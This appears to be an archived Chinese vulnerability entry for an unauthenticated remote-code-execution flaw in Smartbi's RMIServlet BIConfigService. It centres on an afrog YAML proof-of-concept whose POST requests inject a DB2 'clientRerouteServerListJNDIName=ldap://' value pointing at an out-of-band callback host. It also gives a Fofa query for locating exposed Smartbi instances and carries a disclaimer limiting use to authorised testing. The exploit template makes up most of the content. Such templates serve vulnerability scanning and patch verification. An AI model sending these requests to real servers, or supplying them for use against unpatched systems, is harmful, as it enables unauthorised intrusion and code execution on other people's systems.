---
title: 'smartbi-db2-biconfigservice-rce: Smartbi DB2 RCE'
cve: ''
severity: 高危
type: ''
vendor: smartbi
product: smartbi db2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-db2-biconfigservice-rce.yaml
biupoc_url: https://poc.biu.life/ti/T_sayZPBT-0QuaXBW7AOJVQiqsY6S-HiTLJYKxKkJ8ii3PH8NUcSnyA1QUZXk23fyjesykpctE4u84Nf6uiBidDF3mw
references:
- https://www.ch35tnut.com/zh-cn/vulnerability/smartbi-rce/
- https://cn-sec.com/archives/2222224.html
- https://da22le.github.io/smartbi-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C/
- https://idocdown.com/app/articles/blogs/detail/17330
- https://wxb.fzu.edu.cn/info/1015/1891.htm
- https://dev.to/sharon_42e16b8da44dabde6d/smartbi-rce-vulnerability-patch-fast-before-hackers-do-oj5
---

# smartbi-db2-biconfigservice-rce: Smartbi DB2 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T_sayZPBT-0QuaXBW7AOJVQiqsY6S-HiTLJYKxKkJ8ii3PH8NUcSnyA1QUZXk23fyjesykpctE4u84Nf6uiBidDF3mw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：smartbi db2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="SMARTBI"

## PoC

```yaml
id: smartbi-db2-biconfigservice-rce

info:
  name: Smartbi DB2 RCE
  author: xpoc
  severity: critical
  verified: true
  description: |
    Fofa: app="SMARTBI"
  solutions: smartbi 小于v10.5.8(20221125)版本（之前版本打patch.2022-11-22补丁也不行）存在db2命令执行漏洞
  reference:
    - https://www.smartbi.com.cn/patchinfo
  tags: smartbi,rce
  created: 2023/06/22

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r1:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet
      body: className=BIConfigService&methodName=testConnection&params=["DB2_V9","","localhost:6688",":clientRerouteServerListJNDIName=","admin","",{"dameng6":false,"secret-key":null,"secret-key-encrypt-type":"0","token-timeout":"60","require-password":"false"}]
    expression: response.status == 200 && response.body.ibcontains(bytes("stackTrace")) && !response.body.ibcontains(bytes("CLIENT_USER_NOT_LOGIN")) && !response.body.ibcontains(bytes("会存在RCE的安全漏洞"))
  r2:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet
      body: className=BIConfigService&methodName=testConnection&params=["DB2_V9","","localhost:6688","BLUDB:clientRerouteServerListJNDIName=ldap://{{oobDNS}}","admin","",{"dameng6":false,"secret-key":null,"secret-key-encrypt-type":"0","token-timeout":"60","require-password":"false"}]
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
  r3:
    request:
      method: POST
      path: /vision/RMIServlet
      body: className=BIConfigService&methodName=testConnection&params=["DB2_V9","","localhost:6688",":clientRerouteServerListJNDIName=","admin","",{"dameng6":false,"secret-key":null,"secret-key-encrypt-type":"0","token-timeout":"60","require-password":"false"}]
    expression: response.status == 200 && response.body.ibcontains(bytes("stackTrace")) && !response.body.ibcontains(bytes("CLIENT_USER_NOT_LOGIN")) && !response.body.ibcontains(bytes("会存在RCE的安全漏洞"))
  r4:
    request:
      method: POST
      path: /vision/RMIServlet
      body: className=BIConfigService&methodName=testConnection&params=["DB2_V9","","localhost:6688","BLUDB:clientRerouteServerListJNDIName=ldap://{{oobDNS}}","admin","",{"dameng6":false,"secret-key":null,"secret-key-encrypt-type":"0","token-timeout":"60","require-password":"false"}]
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: (r1() && r2()) || (r3() && r4())
```

独立文件：[`pocs/2025/2025_smartbi-db2-biconfigservice-rce-smartbi-db2-rce.yaml`](../../pocs/2025/2025_smartbi-db2-biconfigservice-rce-smartbi-db2-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-db2-biconfigservice-rce.yaml
- https://www.ch35tnut.com/zh-cn/vulnerability/smartbi-rce/
- https://cn-sec.com/archives/2222224.html
- https://da22le.github.io/smartbi-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C/
- https://idocdown.com/app/articles/blogs/detail/17330
- https://wxb.fzu.edu.cn/info/1015/1891.htm
- https://dev.to/sharon_42e16b8da44dabde6d/smartbi-rce-vulnerability-patch-fast-before-hackers-do-oj5
